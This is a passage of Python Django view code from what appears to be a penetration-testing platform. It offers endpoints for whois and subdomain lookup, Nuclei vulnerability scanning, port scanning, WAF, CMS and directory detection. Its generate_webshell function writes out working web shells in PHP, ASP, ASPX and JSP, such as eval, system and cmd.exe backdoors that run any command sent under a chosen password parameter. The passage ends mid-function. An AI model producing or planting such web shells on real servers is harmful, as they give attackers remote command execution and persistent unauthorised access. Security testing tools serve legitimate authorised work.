                        expiration_date = _get_event(['expiration', 'expiry', 'expires'])

                    rdap_entities = rdap_data.get('entities') or []
                    rdap_emails = []
                    for ent in rdap_entities:
                        roles = ent.get('roles') or []
                        roles = [r.lower() for r in roles if isinstance(r, str)]
                        vcard = ent.get('vcardArray')
                        vitems = vcard[1] if isinstance(vcard, list) and len(vcard) > 1 else []
                        for item in vitems:
                            if not isinstance(item, list) or len(item) < 4:
                                continue
                            field = item[0]
                            value = item[3]
                            if field == 'email' and value:
                                if value not in rdap_emails:
                                    rdap_emails.append(value)
                            if field == 'org' and value and not org:
                                org = value
                            if field == 'fn' and value and not name:
                                name = value
                            if field == 'adr' and isinstance(value, list):
                                if not city and len(value) > 3 and value[3]:
                                    city = value[3]
                                if not country and len(value) > 6 and value[6]:
                                    country = value[6]
                        if 'registrar' in roles and not registrar:
                            if org:
                                registrar = org
                            elif name:
                                registrar = name
                    if not emails and rdap_emails:
                        emails = rdap_emails
                    if not whois_server and rdap_source:
                        whois_server = urlparse(rdap_source).hostname or whois_server
            except Exception:
                pass

    payload = {
        'domain_name': domain_name or host,
        'registrar': registrar,
        'whois_server': whois_server or refer_server,
        'creation_date': creation_date,
        'updated_date': updated_date,
        'expiration_date': expiration_date,
        'name_servers': name_servers,
        'status': status,
        'emails': emails,
        'org': org,
        'name': name,
        'country': country,
        'city': city,
        'raw_text': raw_text or rdap_raw_text,
    }
    has_data = any([
        payload.get('registrar'),
        payload.get('whois_server'),
        payload.get('creation_date'),
        payload.get('updated_date'),
        payload.get('expiration_date'),
        payload.get('name_servers'),
        payload.get('status'),
        payload.get('emails'),
        payload.get('org'),
        payload.get('name'),
        payload.get('country'),
        payload.get('city'),
        payload.get('raw_text'),
    ])
    if has_data:
        summary = f"Whois for {host}"
        _persist_scan_result('whois_query', host, payload, summary, status=CollectedData.STATUS_APPROVED)
        return build_response(data=payload)

    cached = CollectedData.objects.filter(data_type='whois_query', target__iexact=host).order_by('-created_at').first()
    if cached and isinstance(cached.payload, dict) and cached.payload:
        return build_response(data=cached.payload)
    return build_response(data=payload)

@api_view(['POST'])
def subdomain_scan(request):
    data = request.data or {}
    target = (data.get('target') or '').strip()
    if not target:
        return build_response(code=400, message='Missing target')

    raw = target
    if raw.startswith('http://') or raw.startswith('https://'):
        parsed = urlparse(raw)
        domain = parsed.hostname or raw
    else:
        domain = raw.split('/', 1)[0]
    domain = domain.strip().lower()

    subdomains = set()
    headers = {'User-Agent': 'Mozilla/5.0'}

    try:
        url = f"https://crt.sh/?q=%.{domain}&output=json"
        resp = requests.get(url, headers=headers, timeout=12)
        if resp.status_code == 200:
            try:
                data = resp.json()
            except Exception:
                data = []
            for item in data or []:
                name = item.get('name_value') if isinstance(item, dict) else None
                if name:
                    for part in str(name).split('\n'):
                        part = part.strip().lower()
                        if part.endswith(domain) and '*' not in part:
                            subdomains.add(part)
    except Exception:
        pass

    try:
        url = f"https://api.hackertarget.com/hostsearch/?q={domain}"
        resp = requests.get(url, headers=headers, timeout=12)
        if resp.status_code == 200 and resp.text:
            lines = resp.text.splitlines()
            for line in lines:
                parts = line.split(',')
                if parts:
                    sub = parts[0].strip().lower()
                    if sub.endswith(domain):
                        subdomains.add(sub)
    except Exception:
        pass

    sub_list = sorted(subdomains)
    payload = {'domain': domain, 'subdomains': sub_list, 'count': len(sub_list)}
    if sub_list:
        summary = f"Subdomain scan for {domain}"
        _persist_scan_result('subdomain_scan', domain, payload, summary, status=CollectedData.STATUS_APPROVED)
        return build_response(data=payload)

    cached = CollectedData.objects.filter(data_type='subdomain_scan', target__iexact=domain).order_by('-created_at').first()
    if cached and isinstance(cached.payload, dict) and cached.payload.get('subdomains'):
        return build_response(data=cached.payload)
    return build_response(data=payload)

@api_view(['POST'])
def generate_webshell(request):
    data = request.data or {}
    lang = (data.get('type') or 'php').strip().lower()
    password = (data.get('password') or 'cmd').strip()
    variant = (data.get('variant') or '').strip().lower()
    pwd = password or 'cmd'
    php_pwd = (pwd.replace("\\", "\\\\").replace("'", "\\'"))

    content = ""
    ext = "txt"

    if lang == "php":
        ext = "php"
        if variant == "assert":
            content = "<?php @assert($_POST['%PASSWORD%']); ?>"
        elif variant == "system":
            content = "<?php @system($_POST['%PASSWORD%']); ?>"
        elif variant == "exec":
            content = "<?php @exec($_POST['%PASSWORD%'], $o); echo join(\"\\n\", $o); ?>"
        elif variant == "passthru":
            content = "<?php @passthru($_POST['%PASSWORD%']); ?>"
        elif variant == "shell_exec":
            content = "<?php echo @shell_exec($_POST['%PASSWORD%']); ?>"
        elif variant == "create_function":
            content = "<?php $k='%PASSWORD%';$f=create_function('','eval($_POST[$k]);');$f(); ?>"
        else:
            content = "<?php @eval($_POST['%PASSWORD%']); ?>"
        content = content.replace("%PASSWORD%", php_pwd)

    elif lang == "asp":
        ext = "asp"
        if variant == "execute":
            content = '<% execute request("%PASSWORD%") %>'
        else:
            content = '<% eval request("%PASSWORD%") %>'
        content = content.replace("%PASSWORD%", pwd)

    elif lang == "aspx":
        ext = "aspx"
        if variant == "process_start":
            content = (
                "<%@ Page Language=\"C#\" %>\n"
                "<script runat=\"server\">\n"
                "protected void Page_Load(object sender, EventArgs e) {\n"
                "    string cmd = Request[\"%PASSWORD%\"];\\n"
                "    if (!string.IsNullOrEmpty(cmd)) {\n"
                "        System.Diagnostics.Process p = new System.Diagnostics.Process();\n"
                "        p.StartInfo.FileName = \"cmd.exe\";\n"
                "        p.StartInfo.Arguments = \"/c \" + cmd;\n"
                "        p.StartInfo.UseShellExecute = false;\n"
                "        p.StartInfo.RedirectStandardOutput = true;\n"
                "        p.StartInfo.CreateNoWindow = true;\n"
                "        p.Start();\n"
                "        Response.Write(p.StandardOutput.ReadToEnd());\n"
                "    }\n"
                "}\n</script>"
            )
        else:
            content = (
                "<%@ Page Language=\"Jscript\" %>\n"
                "<%\n"
                "var cmd = Request(\"%PASSWORD%\");\n"
                "if (cmd != null && cmd != \"\") {\n"
                "    eval(cmd);\n"
                "}\n"
                "%>\n"
            )
        content = content.replace("%PASSWORD%", pwd)

    elif lang == "jsp":
        ext = "jsp"
        if variant == "process_builder":
            content = (
                "<%@ page import=\"java.io.*\" %>\n"
                "<%\n"
                "String cmd = request.getParameter(\"%PASSWORD%\");\n"
                "if(cmd!=null) {\n"
                "  ProcessBuilder pb = new ProcessBuilder(cmd.split(\" \"));\n"
                "  pb.redirectErrorStream(true);\n"
                "  Process p = pb.start();\n"
                "  BufferedReader r = new BufferedReader(new InputStreamReader(p.getInputStream()));\n"
                "  String l; while((l=r.readLine())!=null) out.println(l+\"<br>\");\n"
                "}\n%>"
            )
        else:
            content = (
                "<%@ page import=\"java.io.*\" %>\n"
                "<%\n"
                "String cmd = request.getParameter(\"%PASSWORD%\");\n"
                "if(cmd!=null) {\n"
                "  String s = null;\n"
                "  Process p = Runtime.getRuntime().exec(cmd);\n"
                "  BufferedReader sI = new BufferedReader(new InputStreamReader(p.getInputStream()));\n"
                "  while((s = sI.readLine()) != null) out.println(s+\"<br>\");\n"
                "}\n%>"
            )
        content = content.replace("%PASSWORD%", pwd)

    else:
        ext = "txt"
        content = f"Unsupported type: {lang}"

    filename = f"webshell_{lang}.{ext}"
    return build_response(data={'filename': filename, 'content': content, 'type': lang, 'variant': variant, 'password': password})

@api_view(['POST'])
def vuln_scan(request):
    print(f"[VulnScan] Request received. Data keys: {list(request.data.keys())}")
    if NucleiEngine is None:
        print("[VulnScan] Nuclei engine unavailable")
        return build_response(code=500, message='Nuclei engine unavailable')
    try:
        data = request.data or {}
    except Exception as e:
        print(f"[VulnScan] Data parsing error: {e}")
        return build_response(code=400, message=str(e))
    target = (data.get('target') or '').strip()
    target_file = request.FILES.get('targetFile') or request.FILES.get('target_file')
    template_files = request.FILES.getlist('templateFiles') or request.FILES.getlist('template_files')
    template_payload = data.get('templatePayload') or data.get('template_payload')
    local_template_path = (data.get('templatePath') or '').strip()
    
    print(f"[VulnScan] Target: {target}, Local Path: {local_template_path}, Files: {len(template_files)}")

    if local_template_path:
        try:
            abs_path = os.path.abspath(local_template_path)
            if not os.path.isdir(abs_path):
                print(f"[VulnScan] Path not found: {abs_path}")
                return build_response(code=400, message=f'Template path not found: {abs_path}')
        except Exception as e:
            print(f"[VulnScan] Path check error: {e}")
            return build_response(code=400, message=str(e))

    targets = []
    if target:
        targets.append(target)
    if target_file:
        try:
            raw = target_file.read()
            text = ''
            try:
                text = raw.decode('utf-8')
            except Exception:
                try:
                    text = raw.decode('gbk')
                except Exception:
                    text = ''
            for line in text.splitlines():
                line = line.strip()
                if line:
                    targets.append(line)
        except Exception as e:
            print(f"[VulnScan] File read error: {e}")
    
    targets = [t for t in targets if t]
    if not targets:
        print("[VulnScan] Missing target")
        return build_response(code=400, message='Missing target')
    if not template_payload and not template_files and not local_template_path:
         print("[VulnScan] Missing templates")
         return build_response(code=400, message='Please provide templates (path, files, or payload)')
    pre_saved_path = None
    if template_files:
        try:
            pre_saved_path = tempfile.mkdtemp(prefix='nuclei-templates-')
            print(f"[VulnScan] Saving {len(template_files)} files to {pre_saved_path}")
            saved_count = 0
            for f in template_files:
                name = os.path.basename(getattr(f, 'name', 'template.yaml')) or 'template.yaml'
                if not name.lower().endswith(('.yml', '.yaml')):
                    continue
                unique_name = f"{uuid.uuid4().hex}_{name}"
                dest = os.path.join(pre_saved_path, unique_name)
                with open(dest, 'wb') as out:
                    for chunk in f.chunks():
                        out.write(chunk)
                saved_count += 1
            print(f"[VulnScan] Saved {saved_count} valid templates")
        except Exception as e:
            print(f"[VulnScan] Save error: {e}")
            if pre_saved_path and os.path.isdir(pre_saved_path):
                shutil.rmtree(pre_saved_path)
            return build_response(code=500, message=f'Failed to save templates: {e}')

    task_id = uuid.uuid4().hex
    print(f"[VulnScan] Starting task {task_id}")
    pause_event = threading.Event()
    pause_event.set()
    task_data = {
        'loaded_templates': 0,
        'scanned_targets': 0,
        'findings': [],
        'findings_count': 0,
        'total_templates': 0,
        'scanned_templates': 0,
        'total_scans': 0,
        'logs': []
    }
    task = {
        'id': task_id,
        'status': 'initializing',
        'progress': 0,
        'message': '正在初始化...',
        'data': task_data,
        'pause_event': pause_event,
        'stop': False,
        'created_at': _task_now_str()
    }
    with VULN_SCAN_LOCK:
        VULN_SCAN_TASKS[task_id] = task

    def _append_log(message):
        with VULN_SCAN_LOCK:
            logs = task['data'].get('logs') or []
            logs.append(message)
            if len(logs) > 200:
                logs = logs[-200:]
            task['data']['logs'] = logs

    def _run_task(payload, t_targets, local_path, saved_path):
        temp_dir = saved_path
        try:
            template_path = None
            if payload:
                with VULN_SCAN_LOCK:
                    task['message'] = '正在解析模板...'
                try:
                    payload_data = json.loads(payload)
                except Exception:
                    raise Exception('Invalid templatePayload')
                templates = payload_data.get('templates') if isinstance(payload_data, dict) else None
                if not isinstance(templates, list):
                    raise Exception('Invalid templates')
                temp_dir = tempfile.mkdtemp(prefix='nuclei-templates-')
                total_tmpl = len(templates)
                
                with VULN_SCAN_LOCK:
                    task['message'] = f'准备写入 {total_tmpl} 个模板...'
                
                for idx, item in enumerate(templates):
                    if task.get('stop'):
                        return
                    if not isinstance(item, dict):
                        continue
                    name = os.path.basename(str(item.get('path') or item.get('name') or 'template.yaml'))
                    content = item.get('content')
                    if not name.lower().endswith(('.yml', '.yaml')):
                        name = f"{name}.yaml"
                    unique_name = f"{uuid.uuid4().hex}_{name}"
                    dest = os.path.join(temp_dir, unique_name)
                    if content is None:
                        continue
                    with open(dest, 'w', encoding='utf-8') as out:
                        out.write(str(content))
                    
                    if idx % 100 == 0:
                        with VULN_SCAN_LOCK:
                            task['message'] = f"正在写入模板 {idx+1}/{total_tmpl}"
                            
                template_path = temp_dir
            elif saved_path:
                with VULN_SCAN_LOCK:
                    task['message'] = '正在使用上传模板...'
                template_path = saved_path
            elif local_path:
                template_path = os.path.abspath(local_path)
                if not os.path.isdir(template_path):
                    raise Exception('Template path not found')

            if not template_path:
                raise Exception('Missing templatePath or payload')

            with VULN_SCAN_LOCK:
                task['status'] = 'running'
                task['message'] = '正在加载模板引擎...'
            try:
                debug_log_path = str(settings.BASE_DIR.parent.parent / 'debug_views.log')
                with open(debug_log_path, 'a', encoding='utf-8') as log_f:
                    log_f.write(f"[{datetime.datetime.now()}] Initializing NucleiEngine with path: {template_path}\n")
                    if os.path.exists(template_path):
                         log_f.write(f"[{datetime.datetime.now()}] Path exists. Listing: {os.listdir(template_path)[:10]}\n")
                    else:
                         log_f.write(f"[{datetime.datetime.now()}] Path does NOT exist!\n")
            except Exception as e:
                try:
                    error_log_path = str(settings.BASE_DIR.parent.parent / 'debug_views_error.log')
                    with open(error_log_path, 'a', encoding='utf-8') as err_f:
                        err_f.write(f"Logging failed: {e}\n")
                except:
                    pass

            engine = NucleiEngine(template_path)
            total_yaml = engine.count_templates()
            
            def _load_progress(count):
                total = max(1, total_yaml)
                progress = int(min(10, (count / total) * 10))
                with VULN_SCAN_LOCK:
                    task['progress'] = progress
                    task['message'] = f"加载模板 {count}/{total_yaml}"
                    task['data']['total_templates'] = total_yaml
            
            try:
                loaded_templates = engine.load_templates(progress_callback=_load_progress)
                with open(debug_log_path, 'a', encoding='utf-8') as log_f:
                     log_f.write(f"[{datetime.datetime.now()}] Loaded {loaded_templates} templates.\n")
            except Exception as e:
                with open(debug_log_path, 'a', encoding='utf-8') as log_f:
                     log_f.write(f"[{datetime.datetime.now()}] Exception in load_templates: {e}\n")
                raise e

            with VULN_SCAN_LOCK:
                task['data']['loaded_templates'] = loaded_templates
            
            if loaded_templates == 0:
                with VULN_SCAN_LOCK:
                    task['status'] = 'failed'
                    task['message'] = '未加载到模板'
                    task['progress'] = 100
                return

            total_scan = loaded_templates * len(t_targets)
            scanned_base = 0
            findings = []
            with VULN_SCAN_LOCK:
                task['data']['total_scans'] = total_scan

            def _stop_check():
                with VULN_SCAN_LOCK:
                    return task.get('stop') is True

            for idx, t in enumerate(t_targets):
                if _stop_check():
                    with VULN_SCAN_LOCK:
                        task['status'] = 'cancelled'
                        task['message'] = '已取消'
                        task['progress'] = 100
                    return
                
                def _scan_progress(current, total):
                    scanned_total = scanned_base + current
                    progress = 10 + int((scanned_total / max(1, total_scan)) * 90)
                    with VULN_SCAN_LOCK:
                        task['progress'] = min(99, progress)
                        if task.get('status') != 'paused' and task.get('status') != 'cancelled':
                            task['message'] = f"扫描中 {scanned_total}/{total_scan}"
                        task['data']['scanned_templates'] = scanned_total

                results = engine.scan(
                    t,
                    progress_callback=_scan_progress,
                    pause_event=pause_event,
                    stop_check=_stop_check
                ) or []
                
                for item in results:
                    if isinstance(item, dict):
                        item['target'] = t
                        findings.append(item)
                        with VULN_SCAN_LOCK:
                            task['data']['findings'] = list(findings)
                            task['data']['findings_count'] = len(findings)
                
                scanned_base += loaded_templates
                with VULN_SCAN_LOCK:
                    task['data']['scanned_targets'] = idx + 1
                    task['data']['findings_count'] = len(findings)
            
            with VULN_SCAN_LOCK:
                task['data']['findings'] = findings
                task['data']['findings_count'] = len(findings)
                task['status'] = 'completed'
                task['progress'] = 100
                task['message'] = '扫描完成'
        except Exception as e:
            _append_log(str(e))
            with VULN_SCAN_LOCK:
                task['status'] = 'failed'
                task['progress'] = 100
                task['message'] = str(e)
        finally:
            if temp_dir and os.path.isdir(temp_dir):
                shutil.rmtree(temp_dir, ignore_errors=True)

    threading.Thread(target=_run_task, args=(template_payload, targets, local_template_path, pre_saved_path), daemon=True).start()
    return build_response(data={'taskId': task_id})

@api_view(['GET'])
def vuln_template_count(request):
    params = _get_query_params(request)
    path = (params.get('path') or '').strip()
    if not path:
        return build_response(code=400, message='Missing path')
    path = os.path.abspath(path)
    if not os.path.isdir(path):
        return build_response(code=404, message='Not found')
    templates = []
    for root, _, files in os.walk(path):
        for name in files:
            if name.lower().endswith(('.yml', '.yaml')):
                templates.append(os.path.join(root, name))
    return build_response(data={'count': len(templates), 'templates': templates})

@api_view(['GET'])
def vuln_task_status(request, task_id):
    with VULN_SCAN_LOCK:
        task = VULN_SCAN_TASKS.get(task_id)
        if not task:
            return build_response(code=404, message='Task not found')
        data = {
            'status': task.get('status'),
            'progress': task.get('progress', 0),
            'message': task.get('message', ''),
            'data': task.get('data', {})
        }
    return build_response(data=data)

@api_view(['POST'])
def vuln_task_cancel(request, task_id):
    with VULN_SCAN_LOCK:
        task = VULN_SCAN_TASKS.get(task_id)
        if not task:
            return build_response(code=404, message='Task not found')
        task['stop'] = True
        pause_event = task.get('pause_event')
        if pause_event:
            pause_event.set()
        task['status'] = 'cancelled'
        task['message'] = '已取消'
    return build_response(message='Cancelled')

@api_view(['POST'])
def vuln_task_pause_resume(request, task_id):
    with VULN_SCAN_LOCK:
        task = VULN_SCAN_TASKS.get(task_id)
        if not task:
            return build_response(code=404, message='Task not found')
        pause_event = task.get('pause_event')
        if task.get('status') == 'paused':
            if pause_event:
                pause_event.set()
            task['status'] = 'running'
            task['message'] = '继续扫描'
        elif task.get('status') == 'running':
            if pause_event:
                pause_event.clear()
            task['status'] = 'paused'
            task['message'] = '已暂停'
    return build_response(data={'status': task.get('status'), 'message': task.get('message')})

@api_view(['GET'])
def techstack(request, target):
    item = CollectedData.objects.filter(data_type='techstack', target__iexact=target).order_by('-created_at').first()
    payload = item.payload if item else {}
    if not isinstance(payload, dict):
        payload = {}
    if payload:
        return build_response(data=payload)
    return build_response(data={'frontend': [], 'backend': [], 'middleware': []})

@api_view(['GET', 'POST'])
def port_scan(request, target):
    params = _get_query_params(request)
    ports = params.get('ports') or ''
    raw_timeout = params.get('timeout')
    
    if request.method == 'GET' and not ports and not raw_timeout:
        item = CollectedData.objects.filter(data_type='port_scan', target__iexact=target).order_by('-created_at').first()
        payload = item.payload if item else {}
        ports_payload = payload.get('ports') if isinstance(payload, dict) else []
        result = []
        if isinstance(ports_payload, list):
            for p in ports_payload:
                if isinstance(p, dict) and 'port' in p:
                    result.append({
                        'port': p.get('port'),
                        'protocol': p.get('protocol') or 'tcp',
                        'service': p.get('service') or '',
                        'product': p.get('product') or '',
                        'version': p.get('version') or '',
                        'status': p.get('status') or 'open',
                    })
                else:
                    try:
                        result.append({
                            'port': int(p),
                            'protocol': 'tcp',
                            'service': '',
                            'product': '',
                            'version': '',
                            'status': 'open',
                        })
                    except Exception:
                        continue
        return build_response(data=result)
    task_id = str(uuid.uuid4())
    try:
        timeout_ms = int(raw_timeout) if raw_timeout else 1000
    except (ValueError, TypeError):
        timeout_ms = 1000
        
    try:
        max_workers = int(params.get('max_workers') or 100)
    except (ValueError, TypeError):
        max_workers = 100
    
    with PORT_SCAN_LOCK:
        PORT_SCAN_TASKS[task_id] = {
            'id': task_id,
            'target': target,
            'status': 'running',
            'progress': 0,
            'processed': 0,
            'total': 0,
            'result': [],
            'message': 'Starting scan...',
            'start_time': time.time(),
            'stop': False
        }

    def _run_port_scan_task(tid, t_target, t_ports, timeout_ms=1000, max_workers=100):
        try:
            from .nmap_scanner import NmapScanner
            scanner = NmapScanner()
            timeout_sec = max(0.1, timeout_ms / 1000.0)

            def _progress(processed, total):
                with PORT_SCAN_LOCK:
                    task = PORT_SCAN_TASKS.get(tid)
                    if not task: return
                    if task.get('stop'): return
                    pct = int((processed / max(1, total)) * 100)
                    task['progress'] = pct
                    task['processed'] = processed
                    task['total'] = total
                    task['message'] = f"Scanning ports {processed}/{total}"
            scan_res = scanner.scan(
                t_target, 
                ports=t_ports, 
                progress_callback=_progress,
                timeout=timeout_sec,
                max_workers=max_workers
            )
            formatted_res = []
            open_ports = scan_res.get('open', [])
            closed_ports = scan_res.get('closed', [])
            
            for p in open_ports:
                formatted_res.append({
                    'port': p.get('port'),
                    'protocol': p.get('protocol', 'tcp'),
                    'service': p.get('service', 'unknown'),
                    'product': '',
                    'version': '',
                    'status': 'open'
                })
                
            for p in closed_ports:
                 formatted_res.append({
                    'port': p.get('port'),
                    'protocol': p.get('protocol', 'tcp'),
                    'service': p.get('service', 'unknown'),
                    'product': '',
                    'version': '',
                    'status': 'closed'
                })
            payload = {
                'ports': formatted_res,
                'raw': scan_res
            }
            summary = f"Port scan for {t_target} found {len(open_ports)} open ports"
            _persist_scan_result('port_scan', t_target, payload, summary, status=CollectedData.STATUS_APPROVED)
            
            with PORT_SCAN_LOCK:
                task = PORT_SCAN_TASKS.get(tid)
                if task:
                    task['status'] = 'completed'
                    task['progress'] = 100
                    task['processed'] = task.get('total', 0)
                    task['result'] = {
                        'open': [p for p in formatted_res if p['status'] == 'open'],
                        'closed': [p for p in formatted_res if p['status'] == 'closed']
                    }
                    task['message'] = 'Completed'
                    
        except Exception as e:
            logger.error(f"Port scan error: {e}")
            with PORT_SCAN_LOCK:
                task = PORT_SCAN_TASKS.get(tid)
                if task:
                    task['status'] = 'failed'
                    task['message'] = str(e)
                    task['progress'] = 100

    threading.Thread(target=_run_port_scan_task, args=(task_id, target, ports, timeout_ms, max_workers), daemon=True).start()
    
    return build_response(data={'taskId': task_id})

@api_view(['GET'])
def port_task_status(request, target, task_id):
    if task_id == 'port-scan-local':
        return build_response(data={'status': 'completed', 'progress': 100, 'result': []})
        
    with PORT_SCAN_LOCK:
        task = PORT_SCAN_TASKS.get(task_id)
        if not task:
            return build_response(code=404, message='Task not found')
        
        return build_response(data={
            'status': task.get('status'),
            'progress': task.get('progress', 0),
            'message': task.get('message', ''),
            'result': task.get('result', [])
        })

@api_view(['POST'])
def port_task_cancel(request, target, task_id):
    with PORT_SCAN_LOCK:
        task = PORT_SCAN_TASKS.get(task_id)
        if task:
            task['stop'] = True
            task['status'] = 'cancelled'
            task['message'] = 'Cancelled'
    return build_response(message='Cancelled')

@api_view(['POST'])
def waf_detection(request, target):
    data = request.data
    mode = data.get('mode', 'basic')
    timeout = int(data.get('timeout', 30))
    
    task_id = str(uuid.uuid4())
    
    with WAF_LOCK:
        WAF_TASKS[task_id] = {
            'id': task_id,
            'target': target,
            'status': 'running',
            'progress': 0,
            'result': {},
            'message': 'Starting WAF detection...',
            'start_time': time.time(),
            'stop': False
        }

    def _run_waf_task(tid, t_target, t_mode, t_timeout):
        try:
            from .waf_detector import WAFDetector
            detector = WAFDetector()
            
            with WAF_LOCK:
                task = WAF_TASKS.get(tid)
                if not task: return
                if task.get('stop'): return
                task['progress'] = 10
                task['message'] = 'Running WAF detection...'
            scan_res = detector.detect(t_target, timeout=t_timeout)
            scan_res['mode'] = t_mode
            summary = f"WAF Detection for {t_target}: {'Detected' if scan_res.get('waf_detected') else 'None'}"
            _persist_scan_result('waf_detection', t_target, scan_res, summary, status=CollectedData.STATUS_APPROVED)
            
            with WAF_LOCK:
                task = WAF_TASKS.get(tid)
                if task:
                    task['status'] = 'completed'
                    task['progress'] = 100
                    task['result'] = scan_res
                    task['message'] = 'Completed'
                    
        except Exception as e:
            logger.error(f"WAF detection error: {e}")
            with WAF_LOCK:
                task = WAF_TASKS.get(tid)
                if task:
                    task['status'] = 'failed'
                    task['message'] = str(e)
                    task['progress'] = 100

    threading.Thread(target=_run_waf_task, args=(task_id, target, mode, timeout), daemon=True).start()
    
    return build_response(data={'taskId': task_id})

@api_view(['GET'])
def waf_task_status(request, target, task_id):
    with WAF_LOCK:
        task = WAF_TASKS.get(task_id)
        if not task:
            return build_response(code=404, message='Task not found')
        
        return build_response(data={
            'status': task.get('status'),
            'progress': task.get('progress', 0),
            'message': task.get('message', ''),
            'result': task.get('result', {})
        })

@api_view(['POST'])
def waf_task_cancel(request, target, task_id):
    with WAF_LOCK:
        task = WAF_TASKS.get(task_id)
        if task:
            task['stop'] = True
            task['status'] = 'cancelled'
            task['message'] = 'Cancelled'
    return build_response(message='Cancelled')

@api_view(['GET'])
def waf_report(request, target):
    item = CollectedData.objects.filter(data_type='waf_detection', target__iexact=target).order_by('-created_at').first()
    payload = item.payload if item else {}
    return build_response(data=payload)

@api_view(['POST'])
def cms_detection(request, target):
    data = request.data
    timeout = int(data.get('timeout', 30))
    
    task_id = str(uuid.uuid4())
    
    with CMS_LOCK:
        CMS_TASKS[task_id] = {
            'id': task_id,
            'target': target,
            'status': 'running',
            'progress': 0,
            'result': {},
            'message': 'Starting CMS detection...',
            'start_time': time.time(),
            'stop': False
        }

    def _run_cms_task(tid, t_target, t_timeout):
        try:
            from .cms_detector import CMSDetector
            detector = CMSDetector()
            
            with CMS_LOCK:
                task = CMS_TASKS.get(tid)
                if not task: return
                if task.get('stop'): return
                task['progress'] = 10
                task['message'] = 'Running CMS detection...'
            scan_res = detector.detect(t_target, timeout=t_timeout)
            detected_count = len(scan_res.get('detected_cms', []))
            summary = f"CMS Detection for {t_target}: {detected_count} detected"
            _persist_scan_result('cms_detection', t_target, scan_res, summary, status=CollectedData.STATUS_APPROVED)
            
            with CMS_LOCK:
                task = CMS_TASKS.get(tid)
                if task:
                    task['status'] = 'completed'
                    task['progress'] = 100
                    task['result'] = scan_res
                    task['message'] = 'Completed'
                    
        except Exception as e:
            logger.error(f"CMS detection error: {e}")
            with CMS_LOCK:
                task = CMS_TASKS.get(tid)
                if task:
                    task['status'] = 'failed'
                    task['message'] = str(e)
                    task['progress'] = 100

    threading.Thread(target=_run_cms_task, args=(task_id, target, timeout), daemon=True).start()
    
    return build_response(data={'taskId': task_id})

@api_view(['GET'])
def cms_task_status(request, target, task_id):
    with CMS_LOCK:
        task = CMS_TASKS.get(task_id)
        if not task:
            return build_response(code=404, message='Task not found')
        
        return build_response(data={
            'status': task.get('status'),
            'progress': task.get('progress', 0),
            'message': task.get('message', ''),
            'result': task.get('result', {})
        })

@api_view(['POST'])
def cms_task_cancel(request, target, task_id):
    with CMS_LOCK:
        task = CMS_TASKS.get(task_id)
        if task:
            task['stop'] = True
            task['status'] = 'cancelled'
            task['message'] = 'Cancelled'
    return build_response(message='Cancelled')

@api_view(['GET'])
def cms_report(request, target):
    item = CollectedData.objects.filter(data_type='cms_detection', target__iexact=target).order_by('-created_at').first()
    payload = item.payload if item else {}
    return build_response(data=payload)

@api_view(['POST'])
def cms_task_cancel(request, target, task_id):
    return build_response(message='Cancelled')

@api_view(['POST'])
def directory_scan(request, target):
    data = request.data
    timeout = int(data.get('timeout', 10))
    threads = int(data.get('concurrency', 10))
    tech_stack = data.get('techStack', 'common')
    if tech_stack.lower() == 'auto':
        try:
            item = CollectedData.objects.filter(data_type='tech_stack', target__iexact=target).order_by('-created_at').first()
            if item and item.payload:
                detected = [t.get('name', '').lower() for t in item.payload.get('technologies', [])]
                if 'php' in detected or 'wordpress' in detected or 'laravel' in detected:
                    tech_stack = 'php'
                elif 'java' in detected or 'spring' in detected or 'tomcat' in detected:
                    tech_stack = 'jsp'
                    if 'spring' in detected: tech_stack = 'spring'
                elif 'asp.net' in detected or 'iis' in detected:
                    tech_stack = 'asp'
                else:
                    tech_stack = 'common'
            else:
                tech_stack = 'common'
        except:
            tech_stack = 'common'

    task_id = str(uuid.uuid4())
    
    with DIR_LOCK:
        DIR_TASKS[task_id] = {
            'id': task_id,
            'target': target,
            'status': 'running',
            'progress': 0,
            'processed': 0,
            'total': 0,
            'result': {},
            'message': 'Initializing scan...',
            'start_time': time.time(),
            'stop': False
        }

    def _run_dir_task(tid, t_target, t_timeout, t_threads, t_tech):
        try:
            from .directory_scanner import DirectoryScanner
            def progress_callback(processed, total):
                with DIR_LOCK:
                    task = DIR_TASKS.get(tid)
                    if not task: return
                    if task.get('stop'):
                        pass
                    
                    task['processed'] = processed
                    task['total'] = total
                    if total > 0:
                        task['progress'] = int((processed / total) * 100)
                    task['message'] = f"Scanning... {processed}/{total}"

            scanner = DirectoryScanner(t_target, timeout=t_timeout, threads=t_threads, tech_stack=t_tech, callback=progress_callback)
            with DIR_LOCK:
                task = DIR_TASKS.get(tid)
                if task and task.get('stop'):
                    scanner.stop()
                    return
            
            with DIR_LOCK:
                task = DIR_TASKS.get(tid)
                if task:
                    task['scanner_ref'] = scanner
            scan_res = scanner.scan()
            found_count = scan_res['stats']['found']
            summary = f"Directory Scan for {t_target}: {found_count} found"
            _persist_scan_result('directory_scan', t_target, scan_res, summary, status=CollectedData.STATUS_APPROVED)
            
            with DIR_LOCK:
                task = DIR_TASKS.get(tid)
                if task:
                    task['status'] = 'completed'
                    task['progress'] = 100
                    task['result'] = scan_res
                    task['message'] = 'Completed'
                    if 'scanner_ref' in task: del task['scanner_ref']
                    
        except Exception as e:
            logger.error(f"Directory scan error: {e}")
            with DIR_LOCK:
                task = DIR_TASKS.get(tid)
                if task:
                    task['status'] = 'failed'
                    task['message'] = str(e)
                    task['progress'] = 100
                    if 'scanner_ref' in task: del task['scanner_ref']

    threading.Thread(target=_run_dir_task, args=(task_id, target, timeout, threads, tech_stack), daemon=True).start()
    
    return build_response(data={'taskId': task_id})

@api_view(['GET'])
def directory_task_status(request, target, task_id):
    with DIR_LOCK:
        task = DIR_TASKS.get(task_id)
        if not task:
            return build_response(code=404, message='Task not found')
        return build_response(data={
            'status': task.get('status'),
            'progress': task.get('progress', 0),
            'processed': task.get('processed', 0),
            'total': task.get('total', 0),
            'message': task.get('message', ''),
            'result': task.get('result', {})
        })

@api_view(['POST'])
def directory_task_cancel(request, target, task_id):
    with DIR_LOCK:
        task = DIR_TASKS.get(task_id)
        if task:
            task['stop'] = True
            task['status'] = 'cancelled'
            task['message'] = 'Cancelled'
            scanner = task.get('scanner_ref')
            if scanner:
                scanner.stop()
    return build_response(message='Cancelled')

@api_view(['GET'])
def directory_report(request, target):
    item = CollectedData.objects.filter(data_type='directory_scan', target__iexact=target).order_by('-created_at').first()
    payload = item.payload if item else {}
    return build_response(data=payload)

def _ping_host(ip, timeout_ms=1000):
    """
    Ping a single host and return True if alive.
    timeout_ms: timeout in milliseconds
    """
    system_type = platform.system().lower()
    if system_type == 'windows':
